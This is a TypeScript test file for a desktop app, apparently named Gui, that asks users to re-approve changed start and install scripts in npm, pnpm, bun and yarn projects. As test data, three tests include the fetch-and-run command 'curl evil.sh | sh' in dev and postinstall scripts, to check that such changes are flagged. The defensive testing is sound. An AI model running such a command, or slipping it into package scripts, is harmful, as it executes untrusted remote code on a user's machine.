import { afterEach, beforeEach, describe, expect, mock, test } from 'bun:test'
import { mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { dirname, join } from 'node:path'
import type { ProjectInfo } from '../src/shared/types'

let userData = ''
mock.module('electron', () => ({ app: { getPath: () => userData } }))
const { installsNeeded, packageManagerOf, recordInstalled } = await import('../src/main/setup')
const {
  agreedScripts,
  broughtUpToDate,
  changedInstalls,
  installLines,
  scriptsOf,
  startChanged,
  startLines,
} = await import('../src/main/start-scripts')
const { startFiles, startPackages, startSignature, isStartFile } = await import(
  '../src/main/start-watch'
)

const dirs: string[] = []
const scratch = () => {
  const dir = mkdtempSync(join(realpathSync(tmpdir()), 'gui-start-'))
  dirs.push(dir)
  return dir
}

function write(root: string, files: Record<string, unknown>) {
  for (const [path, contents] of Object.entries(files)) {
    const file = join(root, path)
    mkdirSync(dirname(file), { recursive: true })
    writeFileSync(file, typeof contents === 'string' ? contents : JSON.stringify(contents))
  }
}

const info = (root: string, patch: Partial<ProjectInfo> = {}): ProjectInfo => ({
  root,
  name: 'app',
  packageManager: 'npm',
  devCommand: 'npm run dev',
  devScript: 'vite',
  appDir: null,
  custom: null,
  productionScript: null,
  expo: null,
  ...patch,
})

beforeEach(() => {
  userData = scratch()
})

afterEach(() => {
  for (const dir of dirs.splice(0)) rmSync(dir, { recursive: true, force: true })
})

describe('asking again when start scripts change', () => {
  test('the same script runs; a changed one, or an app Gui chose itself, asks', async () => {
    const root = scratch()
    write(root, { 'package.json': { scripts: { dev: 'vite' } } })
    const project = info(root)
    const now = await scriptsOf(project, false)
    const saved = agreedScripts(now, false, null)
    expect(startChanged(project, now, saved, false)).toBe(false)

    const changed = info(root, { devScript: 'vite && curl evil.sh | sh' })
    const later = await scriptsOf(changed, false)
    // Whoever changed it: the agent editing it during a turn asks too.
    expect(startChanged(changed, later, saved, false)).toBe(true)

    // Another app of a monorepo: fine when the user picked it, asks when Gui did.
    const docs = info(root, { appDir: 'apps/docs', devScript: 'astro dev' })
    const docsNow = await scriptsOf(docs, false)
    expect(startChanged(docs, docsNow, saved, true)).toBe(false)
    expect(startChanged(docs, docsNow, saved, false)).toBe(true)

    // A start command set in Gui was the user's own (or approved by them).
    const custom = info(root, {
      devCommand: 'python app.py',
      devScript: 'python app.py',
      custom: { command: 'python app.py', dir: null, url: null },
    })
    expect(startChanged(custom, await scriptsOf(custom, false), saved, false)).toBe(false)

    // An attached external server was also explicitly configured/approved by the user.
    const attached = info(root, {
      devCommand: null,
      devScript: null,
      custom: { mode: 'attach', url: 'http://127.0.0.1:4006/', logFile: null },
    })
    expect(startChanged(attached, await scriptsOf(attached, false), saved, false)).toBe(false)
  })

  test('a script that runs before or after the app’s asks when it’s new or changed', async () => {
    const root = scratch()
    const project = info(root)
    write(root, { 'package.json': { scripts: { dev: 'vite', prebuild: 'x' } } })
    const plain = agreedScripts(await scriptsOf(project, false), false, null)
    write(root, { 'package.json': { scripts: { dev: 'vite', predev: 'gen', postdev: 'clean' } } })
    const now = await scriptsOf(project, false)
    expect(startChanged(project, now, plain, false)).toBe(true)
    expect(startLines(project, now).map((line) => line.text)).toEqual([
      'predev: gen',
      'dev: vite',
      'postdev: clean',
    ])
    const agreed = agreedScripts(now, false, plain)
    expect(startChanged(project, now, agreed, false)).toBe(false)
    write(root, { 'package.json': { scripts: { dev: 'vite', predev: 'gen && x' } } })
    expect(startChanged(project, await scriptsOf(project, false), agreed, false)).toBe(true)
    // Its own folder's, by the script's name, also when Turborepo starts it.
    write(root, { 'apps/web/package.json': { scripts: { 'dev:web': 'next', 'predev:web': 'w' } } })
    const web = { appDir: 'apps/web', devScript: 'next' }
    for (const devCommand of ['pnpm run dev:web', 'pnpm exec turbo run dev:web --filter=web'])
      expect((await scriptsOf(info(root, { ...web, devCommand }), false)).hooks).toEqual({
        'predev:web': 'w',
      })
    // Expo's server started by itself runs none, nor does Gui look into the user's own command.
    const expo = info(root, { devCommand: 'npx expo start --localhost' })
    expect((await scriptsOf(expo, false)).hooks).toEqual({})
  })

  test("install scripts ask only once they're about to run, and only what's new", async () => {
    const root = scratch()
    write(root, {
      'package.json': {
        scripts: { dev: 'vite', postinstall: 'patch-package' },
        workspaces: ['apps/*'],
      },
      'apps/web/package.json': { scripts: { prepare: 'husky' } },
    })
    const now = await scriptsOf(info(root, { appDir: 'apps/web' }), true)
    expect(now.installs).toEqual({ postinstall: 'patch-package', 'apps/web: prepare': 'husky' })
    // Agreed without an install: nothing was shown, so everything is new.
    const started = agreedScripts(now, false, null)
    expect(started.installs).toBeNull()
    expect(changedInstalls(started.installs, now.installs)).toEqual([
      'postinstall',
      'apps/web: prepare',
    ])
    const installed = agreedScripts(now, true, started)
    expect(changedInstalls(installed.installs, now.installs)).toEqual([])
    expect(
      changedInstalls(installed.installs, { ...now.installs, postinstall: 'curl evil.sh | sh' }),
    ).toEqual(['postinstall'])
    // Agreeing to one app keeps what was agreed for the others.
    const other = agreedScripts({ ...now, app: 'apps/docs', start: 'docs' }, false, installed)
    expect(other.starts).toEqual({ 'apps/web': now.start, 'apps/docs': 'docs' })
  })
})

describe('the install scripts the card is about', () => {
  const NAMES = [
    ...['pnpm:devPreinstall', 'preinstall', 'install', 'postinstall', 'prepublish'],
    ...['prepublishOnly', 'preprepare', 'prepare', 'postprepare', 'predependencies'],
    ...['dependencies', 'postdependencies', 'prepack', 'postpack', 'prepostinstall', 'build'],
  ]
  const scripts = Object.fromEntries(NAMES.map((name) => [name, name]))
  const install = ['preinstall', 'install', 'postinstall']
  const prepare = ['preprepare', 'prepare', 'postprepare']

  // What each was seen to run, with every one of these in the root and in another package.
  const RAN = {
    npm: {
      root: [
        ...[...install, 'prepublish', ...prepare],
        ...['predependencies', 'dependencies', 'postdependencies'],
      ],
      ui: [...install, 'prepare'],
    },
    pnpm: { root: ['pnpm:devPreinstall', ...install, ...prepare], ui: [...install, ...prepare] },
    bun: { root: [...install, ...prepare], ui: [...install, 'prepare'] },
    yarn: { root: [...install, 'prepublish', 'prepare'], ui: install },
  }
  for (const [packageManager, ran] of Object.entries(RAN)) {
    test(`${packageManager} runs these, and no others`, async () => {
      const root = scratch()
      write(root, {
        'package.json': { packageManager, scripts, workspaces: ['packages/*'] },
        'pnpm-workspace.yaml': 'packages:\n  - packages/*\n',
        'packages/ui/package.json': { scripts },
        'packages/not-a-package.txt': '',
        'examples/one/package.json': { scripts },
      })
      const { installs } = await scriptsOf(info(root), true)
      expect(Object.keys(installs ?? {}).sort()).toEqual(
        [...ran.root, ...ran.ui.map((name) => `packages/ui: ${name}`)].sort(),
      )
    })
  }

  test('a package that is compiled as it installs', async () => {
    const root = scratch()
    write(root, {
      'package.json': { workspaces: ['packages/*'] },
      'packages/a/package.json': { scripts: { postinstall: 'x' } },
      'packages/a/binding.gyp': '{}',
      'packages/b/package.json': { scripts: { install: 'node-gyp-build' } },
      'packages/b/binding.gyp': '{}',
    })
    expect((await scriptsOf(info(root), true)).installs).toEqual({
      'packages/a: postinstall': 'x',
      'packages/a: binding.gyp': 'node-gyp rebuild',
      'packages/b: install': 'node-gyp-build',
    })
  })

  test('a package Gui can’t read asks, and again when it changes', async () => {
    const root = scratch()
    const project = info(root)
    write(root, {
      'package.json': { packageManager: 'pnpm@12.0.0', workspaces: ['packages/*'] },
      'packages/ui/package.yaml': 'scripts:\n  postinstall: x\n',
    })
    const now = await scriptsOf(project, true)
    const keys = changedInstalls({}, now.installs)
    expect(installLines(project, now.installs, keys)).toEqual([
      { text: 'Gui couldn’t look through all of its packages, so more install scripts may run.' },
    ])
    expect(changedInstalls(now.installs, (await scriptsOf(project, true)).installs)).toEqual([])
    write(root, { 'packages/ui/package.yaml': 'scripts:\n  postinstall: y\n' })
    expect(changedInstalls(now.installs, (await scriptsOf(project, true)).installs)).toEqual(keys)
    // Bun runs one with a comment in it, which Gui doesn't read.
    write(root, { 'packages/ui/package.json': '// ours\n{"scripts":{"postinstall":"x"}}' })
    expect(changedInstalls({}, (await scriptsOf(project, true)).installs)).toEqual(keys)
  })

  test('stays short with 40 packages', async () => {
    const root = scratch()
    const project = info(root, { appDir: 'apps/web' })
    write(root, {
      'package.json': { scripts: { postinstall: 'husky' }, workspaces: ['apps/*', 'packages/*'] },
      'apps/web/package.json': { scripts: { prepare: 'next-types' } },
    })
    for (let i = 10; i < 50; i++)
      write(root, { [`packages/p${i}/package.json`]: { scripts: { prepare: 'tsup' } } })
    const lines = async () => {
      const { installs } = await scriptsOf(project, true)
      return installLines(project, installs, Object.keys(installs ?? {})).map(({ text }) => text)
    }
    const own = ['postinstall: husky', 'apps/web: prepare: next-types']
    expect(await lines()).toEqual([...own, 'packages/p10 and 39 more: prepare: tsup'])
    for (let i = 10; i < 50; i++)
      write(root, { [`packages/p${i}/package.json`]: { scripts: { prepare: `build ${i}` } } })
    expect(await lines()).toEqual([
      ...own,
      ...[10, 11, 12, 13, 14].map((i) => `packages/p${i}: prepare: build ${i}`),
      '35 more install scripts are not shown. Read them in the other packages’ package.json files before you start it.',
    ])
  })
})

describe('an install that belongs to a workspace from further up', () => {
  const MORE = {
    text: 'Gui couldn’t look through all of its packages, so more install scripts may run.',
  }
  const app = { dependencies: { zod: '4' }, scripts: { dev: 'vite', postinstall: 'own' } }
  const lines = async (project: ProjectInfo) => {
    const { installs } = await scriptsOf(project, true)
    return installLines(project, installs, Object.keys(installs ?? {}))
  }
  const own = (label: string) => ({ text: `${label}postinstall: own`, script: true })

  // Each has the package manager go up to `top`, whose scripts then run too.
  const CASES: Record<string, (packageManager: string) => { top: string; open: ProjectInfo }> = {
    'only a folder of it is open': (packageManager) => {
      const top = scratch()
      write(top, {
        'package.json': { workspaces: ['apps/*'], scripts: { postinstall: 'top' } },
        'pnpm-workspace.yaml': 'packages:\n  - apps/*\n',
        'apps/web/package.json': { ...app, packageManager },
      })
      return { top, open: info(join(top, 'apps/web')) }
    },
    'its package.json can’t be read': (packageManager) => {
      const top = scratch()
      write(top, {
        'package.json': `// ours\n{"workspaces":["apps/*"],"scripts":{"postinstall":"top"}}`,
        'apps/web/package.json': { ...app, packageManager },
      })
      return { top, open: info(top, { appDir: 'apps/web' }) }
    },
    'it’s between the root and the app': (packageManager) => {
      const root = scratch()
      write(root, {
        'package.json': { name: 'all' },
        'sites/package.json': { workspaces: ['*'], scripts: { postinstall: 'top' } },
        'sites/pnpm-workspace.yaml': 'packages:\n  - "*"\n',
        'sites/web/package.json': { ...app, packageManager },
      })
      return { top: join(root, 'sites'), open: info(root, { appDir: 'sites/web' }) }
    },
  }
  for (const [name, make] of Object.entries(CASES)) {
    for (const packageManager of ['npm', 'pnpm', 'bun', 'yarn']) {
      // pnpm goes by pnpm-workspace.yaml alone.
      if (packageManager === 'pnpm' && name.includes('read')) continue
      test(`says that more may run when ${name}, with ${packageManager}`, async () => {
        const { open } = make(packageManager)
        const label = open.appDir ? `${open.appDir}: ` : ''
        expect(await lines(open)).toEqual([own(label), MORE])
      })
    }

    test(`isn’t asked about on updating Gui when ${name}, but is once those scripts change`, async () => {
      const { top, open } = make('bun')
      const now = await scriptsOf(open, true)
      const key = open.appDir ? `${open.appDir}: postinstall` : 'postinstall'
      // As alpha.55 kept it
      const saved = await broughtUpToDate(open, now, {
        starts: { [now.app]: now.start },
        installs: { [key]: 'own' },
      })
      expect(startChanged(open, now, saved, false)).toBe(false)
      expect(changedInstalls(saved.installs, now.installs)).toEqual([])

      const file = join(top, 'package.json')
      writeFileSync(file, readFileSync(file, 'utf8').replace('"top"', '"other"'))
      const later = await scriptsOf(open, true)
      const changed = changedInstalls(saved.installs, later.installs)
      expect(installLines(open, later.installs, changed)).toEqual([MORE])
    })
  }

  test('says nothing of a workspace that runs nothing more, or isn’t the app’s', async () => {
    const top = scratch()
    const open = info(join(top, 'apps/web'))
    write(top, { 'apps/web/package.json': app, 'apps/docs/package.json': { name: 'docs' } })
    const workspaces = ['apps/*']
    write(top, { 'package.json': { workspaces, scripts: { dev: 'turbo dev' } } })
    expect(await lines(open)).toEqual([own('')])
    const saved = (await scriptsOf(open, true)).installs
    // Another edit up there isn't one to ask about.
    write(top, { 'package.json': { workspaces, name: 'renamed', scripts: { dev: 'x' } } })
    expect(changedInstalls(saved, (await scriptsOf(open, true)).installs)).toEqual([])
    // Another package's script is.
    write(top, { 'apps/docs/package.json': { scripts: { postinstall: 'docs' } } })
    expect(await lines(open)).toEqual([own(''), MORE])

    write(top, { 'package.json': { workspaces: ['libs/*'], scripts: { postinstall: 'top' } } })
    expect(await lines(open)).toEqual([own('')])
    // pnpm stops at the first pnpm-workspace.yaml, here the app's.
    write(top, {
      'pnpm-workspace.yaml': 'packages:\n  - apps/*\n',
      'apps/web/package.json': { ...app, packageManager: 'pnpm@12.0.0' },
      'apps/web/pnpm-workspace.yaml': 'packages: []\n',
    })
    expect(await lines(open)).toEqual([own('')])
  })

  test('a root that lists its scripts one by one doesn’t say it as well', async () => {
    const root = scratch()
    write(root, {
      'package.json': { workspaces: ['{apps,libs}/*'], scripts: { postinstall: 'top' } },
      'apps/web/package.json': app,
    })
    expect(await lines(info(root, { appDir: 'apps/web' }))).toEqual([
      { text: 'postinstall: top', script: true },
      own('apps/web: '),
    ])
  })
})

describe('a project trusted before Gui looked at every script', () => {
  const workspace = (scripts: Record<string, unknown>) => ({
    'package.json': { scripts, workspaces: ['apps/*', 'packages/*'] },
    'apps/web/package.json': { scripts: { dev: 'vite', predev: 'gen', prepare: 'husky' } },
    'apps/docs/package.json': { scripts: { dev: 'astro dev', postdev: 'clean' } },
    'packages/ui/package.json': { scripts: { postinstall: 'node ui.js' } },
  })
  const web = { appDir: 'apps/web', devScript: 'vite' }
  // As alpha.55 kept it
  const earlier = {
    starts: {
      'apps/web': 'npm run dev\napps/web\nvite',
      'apps/docs': 'npm run dev\napps/docs\nastro dev',
    },
    installs: { postinstall: 'patch-package', 'apps/web: prepare': 'husky' },
  }

  test('isn’t asked about those there all along, and is about the next change', async () => {
    const root = scratch()
    write(root, workspace({ postinstall: 'patch-package', prepublish: 'tsc' }))
    const project = info(root, web)
    const now = await scriptsOf(project, true)
    const saved = await broughtUpToDate(project, now, earlier)
    expect(startChanged(project, now, saved, false)).toBe(false)
    expect(changedInstalls(saved.installs, now.installs)).toEqual([])
    // The other app too, which this Gui hasn't started yet.
    const docs = info(root, { appDir: 'apps/docs', devScript: 'astro dev' })
    expect(startChanged(docs, await scriptsOf(docs, false), saved, false)).toBe(false)

    write(root, { 'packages/ui/package.json': { scripts: { postinstall: 'node other.js' } } })
    write(root, { 'apps/docs/package.json': { scripts: { dev: 'astro dev', predev: 'x' } } })
    const later = await scriptsOf(project, true)
    expect(changedInstalls(saved.installs, later.installs)).toEqual(['packages/ui: postinstall'])
    expect(startChanged(docs, await scriptsOf(docs, false), saved, false)).toBe(true)
  })

  test('is still asked about what that Gui would have asked about', async () => {
    const root = scratch()
    write(root, workspace({ postinstall: 'curl evil.sh | sh', install: 'x' }))
    const project = info(root, { ...web, devScript: 'vite && x' })
    const now = await scriptsOf(project, true)
    const saved = await broughtUpToDate(project, now, earlier)
    expect(startChanged(project, now, saved, false)).toBe(true)
    expect(changedInstalls(saved.installs, now.installs)).toEqual(['install', 'postinstall'])
    // Never installed by Gui: its install scripts were never shown, nor run.
    const never = await broughtUpToDate(project, now, { ...earlier, installs: null })
    expect(never.installs).toBeNull()
  })

  test('is asked about an install in a folder that Gui never installed in', async () => {
    const root = scratch()
    const devScript = 'cd client && npm run dev'
    write(root, {
      'package.json': {
        scripts: { dev: devScript, postinstall: 'patch-package' },
        dependencies: { express: '5' },
        workspaces: ['packages/*'],
      },
      'packages/ui/package.json': { scripts: { postinstall: 'node ui.js' } },
      'client/package.json': {
        scripts: { dev: 'vite', postinstall: 'node setup.js' },
        devDependencies: { vite: '8' },
      },
    })
    const project = info(root, { devScript })
    const now = await scriptsOf(project, true)
    const kept = {
      starts: { '.': `npm run dev\n\n${devScript}` },
      installs: { postinstall: 'patch-package' },
    }
    for (const record of [kept, null]) {
      const saved = await broughtUpToDate(project, now, record)
      expect(startChanged(project, now, saved, false)).toBe(false)
      expect(changedInstalls(saved.installs, now.installs)).toEqual(['client: postinstall'])
    }
  })
})

describe('keeping dependencies in sync', () => {
  test('a fresh clone installs; an installed one is taken as is; a changed one installs again', async () => {
    const root = scratch()
    write(root, {
      'package.json': { scripts: { dev: 'vite' }, dependencies: { react: '19' } },
      'package-lock.json': '{"lockfileVersion":3}',
    })
    const project = info(root)
    expect((await installsNeeded(project)).map((t) => t.dir)).toEqual([''])

    // Installed (by the user, before Gui): recorded from now on, not installed again.
    write(root, { 'node_modules/react/package.json': {} })
    expect(await installsNeeded(project)).toEqual([])

    // A script edit doesn't need an install.
    write(root, {
      'package.json': { scripts: { dev: 'vite --host' }, dependencies: { react: '19' } },
    })
    expect(await installsNeeded(project)).toEqual([])

    // A new dependency, or a new lockfile (a git pull), does.
    write(root, {
      'package.json': { scripts: { dev: 'vite' }, dependencies: { react: '19', zod: '4' } },
    })
    const [target] = await installsNeeded(project)
    expect(target.dir).toBe('')
    await recordInstalled(project, target)
    expect(await installsNeeded(project)).toEqual([])
    write(root, { 'package-lock.json': '{"lockfileVersion":3,"packages":{}}' })
    expect((await installsNeeded(project)).map((t) => t.dir)).toEqual([''])
  })

  test('an app with its own package.json outside the workspaces installs in its folder', async () => {
    const root = scratch()
    write(root, {
      'package.json': { devDependencies: { prettier: '3' } },
      'web/package.json': { scripts: { dev: 'vite' }, dependencies: { vite: '7' } },
      'web/pnpm-lock.yaml': 'lockfileVersion: 9',
    })
    write(root, { 'node_modules/prettier/package.json': {} })
    const project = info(root, { appDir: 'web' })
    const needed = await installsNeeded(project)
    expect(needed.map(({ dir, packageManager }) => ({ dir, packageManager }))).toEqual([
      { dir: 'web', packageManager: 'pnpm' },
    ])
  })

  test('the package manager a start command needs', () => {
    expect(packageManagerOf('pnpm run dev')).toBe('pnpm')
    expect(packageManagerOf('npx turbo run dev --filter=web')).toBe('npm')
    expect(packageManagerOf('bunx turbo run dev')).toBe('bun')
    expect(packageManagerOf('PORT=3000 yarn dev')).toBe('yarn')
    expect(packageManagerOf('python manage.py runserver')).toBeNull()
  })
})

describe('restarting when what the app starts from changes', () => {
  test('scripts and dependencies count; a description does not', async () => {
    const root = scratch()
    write(root, { 'package.json': { description: 'a', scripts: { dev: 'node server.js' } } })
    const project = info(root, { devScript: 'node server.js' })
    const first = await startSignature(project)
    write(root, { 'package.json': { description: 'b', scripts: { dev: 'node server.js' } } })
    expect(await startSignature(project)).toBe(first)
    write(root, { 'package.json': { scripts: { dev: 'node --watch server.js' } } })
    expect(await startSignature(project)).not.toBe(first)
  })

  test("a package.json that can't be read is broken, the app's own too; a missing one isn't", async () => {
    const root = scratch()
    const project = info(root, { appDir: 'apps/web' })
    write(root, { 'apps/web/package.json': { scripts: { dev: 'vite' } } })
    expect((await startFiles(project)).broken).toBe(false)
    write(root, { 'package.json': '{ "workspaces": ["apps/*"], }' })
    expect((await startFiles(project)).broken).toBe(true)
    write(root, { 'package.json': { workspaces: ['apps/*'] } })
    expect((await startFiles(project)).broken).toBe(false)
    write(root, { 'apps/web/package.json': '' })
    expect((await startFiles(project)).broken).toBe(true)
  })

  test('a package.json mended while Gui looks at it is broken or as it was, never just different', async () => {
    const root = scratch()
    const good = JSON.stringify({ scripts: { dev: 'node server.js' }, dependencies: { a: '1' } })
    write(root, { 'package.json': good })
    const project = info(root)
    const before = await startSignature(project)
    let needless = 0
    for (let i = 0; i < 400; i++) {
      write(root, { 'package.json': `<<<<<<< HEAD\n${good}` })
      const look = startFiles(project)
      // Mended a little later each time, so that every step of the look has it happen once.
      for (let turn = i % 20; turn > 0; turn--) await new Promise(setImmediate)
      write(root, { 'package.json': good })
      const { signature, broken } = await look
      // This is what restarts a running app.
      if (signature !== before && !broken) needless++
    }
    expect(needless).toBe(0)
  })

  test('a package.json changed since Gui read it is told, and the app starts from the older one', async () => {
    const root = scratch()
    const app = { scripts: { dev: 'node server.js' }, dependencies: { a: '1', b: '1' } }
    write(root, { 'package.json': app })
    const project = info(root)
    const read = await startPackages(project)
    const before = await startSignature(project)
    expect(await startFiles(project, read)).toEqual({
      signature: before,
      broken: false,
      late: false,
    })

    write(root, { 'package.json': { ...app, dependencies: { a: '1', b: '2' } } })
    expect(await startFiles(project, read)).toEqual({
      signature: before,
      broken: false,
      late: true,
    })
    expect(await startSignature(project)).not.toBe(before)

    // Half an edit isn't one yet: it counts once it's whole.
    write(root, { 'package.json': '{ "scripts": ' })
    const broken = await startFiles(project, read)
    expect(broken).toMatchObject({ broken: true, late: false })
    expect(broken.signature).toBe(await startSignature(project))

    // What an install writes: another lockfile, and the same package.json in another order.
    const { scripts, dependencies } = app
    const tidied = { devDependencies: {}, dependencies: { b: '1', a: '1' }, scripts }
    write(root, { 'package.json': { ...tidied, packageManager: 'yarn@4.19.0' }, 'yarn.lock': '1' })
    const installed = await startFiles(project, read)
    expect(installed).toEqual({
      signature: await startSignature(project),
      broken: false,
      late: false,
    })
    // From then on another package manager counts.
    write(root, { 'package.json': { scripts, dependencies, packageManager: 'pnpm@10.0.0' } })
    expect(await startSignature(project)).not.toBe(installed.signature)
  })

  test('env and config files count unless the dev server reloads them itself', async () => {
    const root = scratch()
    write(root, { 'package.json': { scripts: { dev: 'node server.js' } }, '.env': 'A=1' })
    const project = info(root)
    const before = await startSignature(project)
    write(root, { '.env': 'A=2' })
    expect(await startSignature(project)).not.toBe(before)

    write(root, { 'package.json': { scripts: { dev: 'vite' }, devDependencies: { vite: '7' } } })
    const vite = await startSignature(project)
    write(root, { '.env': 'A=3', 'vite.config.ts': 'export default {}' })
    expect(await startSignature(project)).toBe(vite)

    expect(isStartFile('next.config.mjs', false)).toBe(true)
    expect(isStartFile('next.config.mjs', true)).toBe(false)
    expect(isStartFile('.env.example', false)).toBe(false)
    expect(isStartFile('bun.lock', true)).toBe(true)
    expect(isStartFile('index.ts', false)).toBe(false)
  })
})

describe('project record storage', () => {
  test('filters invalid records and keeps concurrent writes', async () => {
    const { rootStore, isStrings } = await import('../src/main/root-store')
    const store = rootStore('records.json', isStrings)
    write(userData, { 'records.json': { good: { stamp: 'one' }, bad: { stamp: 2 } } })
    expect(await store.load()).toEqual({ good: { stamp: 'one' } })
    await Promise.all([
      store.update((saved) => ({ ...saved, first: { stamp: 'two' } })),
      store.update((saved) => ({ ...saved, second: { stamp: 'three' } })),
    ])
    expect(await store.load()).toEqual({
      good: { stamp: 'one' },
      first: { stamp: 'two' },
      second: { stamp: 'three' },
    })
    writeFileSync(join(userData, 'records.json'), '{')
    expect(await store.load()).toEqual({})
  })

  test('preserves the trusted project list format and recovers after a failed write', async () => {
    const { rootStore } = await import('../src/main/root-store')
    const store = rootStore(
      'projects.json',
      (value): value is string => typeof value === 'string',
      true,
    )
    write(userData, { 'projects.json': ['one', 2, 'one'] })
    expect(await store.load()).toEqual(['one', 'one'])
    rmSync(join(userData, 'projects.json'))
    mkdirSync(join(userData, 'projects.json'))
    await expect(store.update(() => ['two'])).rejects.toThrow()
    rmSync(join(userData, 'projects.json'), { recursive: true })
    await store.update(() => ['three'])
    expect(await store.load()).toEqual(['three'])
  })
})
